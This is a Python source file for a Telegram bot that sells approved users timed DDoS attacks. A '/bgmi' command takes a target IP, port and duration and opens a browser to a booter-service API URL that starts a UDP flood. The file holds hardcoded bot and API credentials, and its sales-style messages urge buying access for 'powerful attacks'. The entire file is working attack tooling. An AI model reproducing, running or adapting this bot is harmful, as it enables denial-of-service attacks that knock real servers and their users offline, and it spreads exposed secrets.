# Telegram DDoS Bot with Browser Automation (No psutil required)

import telebot
import datetime
import os
import subprocess
import time
import uuid

# ------------------ CONFIG ------------------
BOT_TOKEN = '6921680287:AAEf00gIRvZxLbI25MPCVilc_YNvEd2wXKk'
ADMIN_IDS = ["6281757332""1095303717"]
USER_FILE = "users.txt"
LOG_FILE = "log.txt"

API_URL = "https://satellitestress.st/api/v1/attack/start?key=sk_live_2003892d0f07f1bf1dae6fcef33678b73d0fdac68dcf0f3e71f1873de9b2a705&host={}&port={}&time={}&method=UDP-BIG"

# Edge browser path
BROWSER_PATH = "C:\\Program Files\\Microsoft\\Edge\\Application\\msedge.exe"

# Store active attack windows
active_attacks = {}

bot = telebot.TeleBot(BOT_TOKEN)

# ------------------ USER MANAGEMENT ------------------
def read_users():
    try:
        with open(USER_FILE, "r") as f:
            return [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        return []

def save_users(users_list):
    with open(USER_FILE, "w") as f:
        for uid in users_list:
            f.write(f"{uid}\n")

allowed_user_ids = read_users()
user_approval_expiry = {}

def set_approval_expiry(user_id, duration, unit):
    now = datetime.datetime.now()
    unit = unit.lower()
    if unit in ['hour', 'hours']:
        expiry = now + datetime.timedelta(hours=duration)
    elif unit in ['day', 'days']:
        expiry = now + datetime.timedelta(days=duration)
    elif unit in ['week', 'weeks']:
        expiry = now + datetime.timedelta(weeks=duration)
    elif unit in ['month', 'months']:
        expiry = now + datetime.timedelta(days=30*duration)
    else:
        return False
    user_approval_expiry[user_id] = expiry
    return True

def get_remaining_approval_time(user_id):
    expiry = user_approval_expiry.get(user_id)
    if not expiry:
        return "Not approved"
    remaining = expiry - datetime.datetime.now()
    if remaining.total_seconds() <= 0:
        return "Expired"
    return str(remaining).split('.')[0]

def log_attack(user_id, target, port, duration):
    with open(LOG_FILE, "a") as f:
        f.write(f"[{datetime.datetime.now()}] User:{user_id} | Target:{target} | Port:{port} | Time:{duration}s\n")

# ------------------ BROWSER ATTACK (No psutil, Pure Windows) ------------------
def launch_browser_attack(target, port, duration, chat_id):
    """Opens new Edge window, stores PID, returns window title"""
    
    url = API_URL.format(target, port, duration)
    
    # Generate unique ID for this attack
    attack_id = str(uuid.uuid4())[:8]
    
    # Open new Edge window with the URL
    # Using start command with new window
    cmd = f'start msedge --new-window "{url}"'
    process = subprocess.Popen(cmd, shell=True)
    
    # Wait a bit for window to open and get PID
    time.sleep(2)
    
    # Get the most recent Edge PID using tasklist
    try:
        result = subprocess.run('tasklist /FI "IMAGENAME eq msedge.exe" /FO CSV', 
                               capture_output=True, text=True, shell=True)
        lines = result.stdout.strip().split('\n')
        # Last line usually has the newest process
        if len(lines) > 1:
            last_line = lines[-1]
            # Parse CSV format: "msedge.exe","12345","Console","1","123,456 K"
            parts = last_line.replace('"', '').split(',')
            if len(parts) >= 2:
                pid = parts[1]
            else:
                pid = None
        else:
            pid = None
    except:
        pid = None
    
    active_attacks[chat_id] = {
        'attack_id': attack_id,
        'target': target,
        'port': port,
        'duration': duration,
        'start_time': time.time(),
        'pid': pid
    }
    
    return attack_id

def close_browser_window(chat_id):
    """Closes the attack window using taskkill"""
    
    attack = active_attacks.get(chat_id)
    if not attack:
        return False
    
    # Method 1: Kill by PID if we have it
    if attack.get('pid'):
        try:
            subprocess.run(f'taskkill /PID {attack["pid"]} /F', 
                          capture_output=True, shell=True)
        except:
            pass
    
    # Method 2: Kill Edge windows with the target IP in title (fuzzy match)
    try:
        # Get all Edge window titles
        result = subprocess.run('tasklist /FI "IMAGENAME eq msedge.exe" /V /FO CSV',
                               capture_output=True, text=True, shell=True)
        lines = result.stdout.strip().split('\n')
        
        for line in lines:
            if attack['target'] in line or 'satellitestress' in line:
                # Extract PID from this line
                parts = line.replace('"', '').split(',')
                if len(parts) >= 2:
                    pid = parts[1]
                    subprocess.run(f'taskkill /PID {pid} /F', 
                                 capture_output=True, shell=True)
    except:
        pass
    
    # Remove from active attacks
    del active_attacks[chat_id]
    return True

# ------------------ COMMANDS ------------------
@bot.message_handler(commands=['start'])
def cmd_start(message):
    bot.reply_to(message, f"🎉 **Welcome to the DDOS Bot!** 🎉\n\n"
        "You're about to unlock powerful features, but before you can start, you'll need approval from an admin.\n\n"
        "To get started, simply reach out to an admin or the owner to gain access to the bot's full potential.\n\n"
        "🚀 **Excited to get started?** Contact an admin for approval and you'll be ready to go!\n"
        "👉 **Remember, only approved users can access the /help command!**")

@bot.message_handler(commands=['help'])
def cmd_help(message):
    help_text = """🤖 Commands:
💥 /bgmi <IP> <port> <time> - Launch attack (new Attack)
💥 /myinfo - Your account info
💥 /status - Check active attack
💥 /help"""
    bot.reply_to(message, help_text)

@bot.message_handler(commands=['status'])
def cmd_status(message):
    chat_id = str(message.chat.id)
    if chat_id in active_attacks:
        attack = active_attacks[chat_id]
        elapsed = int(time.time() - attack['start_time'])
        remaining = attack['duration'] - elapsed
        if remaining > 0:
            bot.reply_to(message, f" Active attack on {attack['target']}:{attack['port']}\n⏱️ Remaining: {remaining} seconds")
        else:
            bot.reply_to(message, "⚠️ Attack duration completed, closing window...")
    else:
        bot.reply_to(message, "No active attack running.")

@bot.message_handler(commands=['myinfo'])
def cmd_myinfo(message):
    uid = str(message.chat.id)
    role = "Admin" if uid in ADMIN_IDS else "User"
    expiry = user_approval_expiry.get(uid, "Not Approved")
    remaining = get_remaining_approval_time(uid)
    bot.reply_to(message, f"🆔 ID: {uid}\n🔖 Role: {role}\n📅 Expiry: {expiry}\n⏳ Remaining: {remaining}")

# ------------------ ADMIN COMMANDS ------------------
@bot.message_handler(commands=['admincmd'])
def cmd_admincmd(message):
    if str(message.chat.id) in ADMIN_IDS:
        bot.reply_to(message, "Admin commands:\n/add /remove /allusers /broadcast /stopattack")
    else:
        bot.reply_to(message, "Not admin.")

@bot.message_handler(commands=['stopattack'])
def cmd_stopattack(message):
    if str(message.chat.id) not in ADMIN_IDS:
        bot.reply_to(message, "⛔ **Unauthorized Access!** ⛔\n\n"
            "Oops! It seems like you don't have permission to use the /attack command. To gain access and unleash the power of attacks, you can:\n\n"
            "👉 **Contact an Admin or the Owner for approval.**\n"
            "🌟 **Become a proud supporter and purchase approval.**\n"
            "🔑 **Chat with an admin now and level up your capabilities!**\n\n"
            "🚀 Ready to supercharge your experience? Take action and get ready for powerful attacks!")
        return
    parts = message.text.split()
    if len(parts) < 2:
        bot.reply_to(message, "Usage: /stopattack <chat_id>")
        return
    target_chat = parts[1]
    if target_chat in active_attacks:
        close_browser_window(target_chat)
        bot.reply_to(message, f"✅ Attack stopped for user {target_chat}")
    else:
        bot.reply_to(message, f"No active attack found for {target_chat}")

@bot.message_handler(commands=['add'])
def cmd_add(message):
    if str(message.chat.id) not in ADMIN_IDS:
        bot.reply_to(message, "⛔ **Unauthorized Access!** ⛔\n\n"
            "Oops! It seems like you don't have permission to use the /attack command. To gain access and unleash the power of attacks, you can:\n\n"
            "👉 **Contact an Admin or the Owner for approval.**\n"
            "🌟 **Become a proud supporter and purchase approval.**\n"
            "🔑 **Chat with an admin now and level up your capabilities!**\n\n"
            "🚀 Ready to supercharge your experience? Take action and get ready for powerful attacks!")
        return
    parts = message.text.split()
    if len(parts) < 3:
        bot.reply_to(message, "Usage: /add <userid> <1hour/2days/3weeks/4months>")
        return
    new_user = parts[1]
    dur_str = parts[2]
    try:
        duration = int(dur_str[:-4])
        unit = dur_str[-4:].lower()
        if unit not in ('hour','hours','day','days','week','weeks','month','months'):
            raise ValueError
    except:
        bot.reply_to(message, "Invalid format. Use: 1hour, 2days, 3weeks, 4months")
        return
    if new_user in allowed_user_ids:
        bot.reply_to(message, "User already exists")
        return
    allowed_user_ids.append(new_user)
    save_users(allowed_user_ids)
    set_approval_expiry(new_user, duration, unit)
    bot.reply_to(message, f"✅ User {new_user} added for {duration} {unit}")

@bot.message_handler(commands=['remove'])
def cmd_remove(message):
    if str(message.chat.id) not in ADMIN_IDS:
        bot.reply_to(message, "No permission")
        return
    parts = message.text.split()
    if len(parts) < 2:
        bot.reply_to(message, "Usage: /remove <userid>")
        return
    rem_user = parts[1]
    if rem_user not in allowed_user_ids:
        bot.reply_to(message, "User not found")
        return
    allowed_user_ids.remove(rem_user)
    save_users(allowed_user_ids)
    bot.reply_to(message, f"✅ User {rem_user} removed")

@bot.message_handler(commands=['allusers'])
def cmd_allusers(message):
    if str(message.chat.id) not in ADMIN_IDS:
        bot.reply_to(message, "No permission")
        return
    if not allowed_user_ids:
        bot.reply_to(message, "No users")
        return
    bot.reply_to(message, "Users:\n" + "\n".join(allowed_user_ids))

@bot.message_handler(commands=['broadcast'])
def cmd_broadcast(message):
    if str(message.chat.id) not in ADMIN_IDS:
        bot.reply_to(message, "⛔ **Unauthorized Access!** ⛔\n\n"
            "Oops! It seems like you don't have permission to use the /attack command. To gain access and unleash the power of attacks, you can:\n\n"
            "👉 **Contact an Admin or the Owner for approval.**\n"
            "🌟 **Become a proud supporter and purchase approval.**\n"
            "🔑 **Chat with an admin now and level up your capabilities!**\n\n"
            "🚀 Ready to supercharge your experience? Take action and get ready for powerful attacks!")
        return
    parts = message.text.split(maxsplit=1)
    if len(parts) < 2:
        bot.reply_to(message, "Provide message")
        return
    for uid in allowed_user_ids:
        try:
            bot.send_message(uid, f"📢 Admin: {parts[1]}")
        except:
            pass
    bot.reply_to(message, "Broadcast sent")

# ------------------ MAIN ATTACK COMMAND ------------------
@bot.message_handler(commands=['bgmi'])
def cmd_bgmi(message):
    user_id = str(message.chat.id)
    chat_id = str(message.chat.id)

    # Check authorization
    if user_id not in allowed_user_ids and user_id not in ADMIN_IDS:
        bot.reply_to(message, "⛔ **Unauthorized Access!** ⛔\n\n"
            "Oops! It seems like you don't have permission to use the /attack command. To gain access and unleash the power of attacks, you can:\n\n"
            "👉 **Contact an Admin or the Owner for approval.**\n"
            "🌟 **Become a proud supporter and purchase approval.**\n"
            "🔑 **Chat with an admin now and level up your capabilities!**\n\n"
            "🚀 Ready to supercharge your experience? Take action and get ready for powerful attacks!.")
        return

    # Check if already attacking
    if chat_id in active_attacks:
        bot.reply_to(message, "⚠️ You already have an active attack! Wait or use /status")
        return

    # Parse command
    parts = message.text.split()
    if len(parts) != 4:
        bot.reply_to(message, "✅ Usage: /bgmi <IP> <port> <time (max 240)>")
        return

    target = parts[1]
    try:
        port = int(parts[2])
        duration = int(parts[3])
    except ValueError:
        bot.reply_to(message, "❌ Port and time must be numbers")
        return

    if duration > 240:
        bot.reply_to(message, "❌ Max time is 240 seconds")
        return

    # Log attack
    log_attack(user_id, target, port, duration)

    # Send confirmation
    bot.reply_to(message, f"🚀 Attack Started on {target}:{port} for {duration} seconds\n🌐 Attack in progress.\n⏳ Wait .")

    # Launch browser attack
    try:
        attack_id = launch_browser_attack(target, port, duration, chat_id)
        
        # Wait for attack duration
        time.sleep(duration + 2)
        
        # Close ONLY this attack window
        close_browser_window(chat_id)
        
        bot.reply_to(message, f"✅ Attack completed on {target}:{port}\n🪦")
        
    except Exception as e:
        bot.reply_to(message, f"❌ Error: {str(e)}")
        if chat_id in active_attacks:
            close_browser_window(chat_id)

# ------------------ RUN ------------------
if __name__ == "__main__":
    print("🤖 Bot Started with Browser Automation (No psutil required)")
    print(f"📍 Browser: Microsoft Edge")
    print("✅ Each attack opens NEW window → auto-closes after time up")
    
    while True:
        try:
            bot.polling(none_stop=True)
        except Exception as e:
            print(f"Error: {e}")
            time.sleep(5)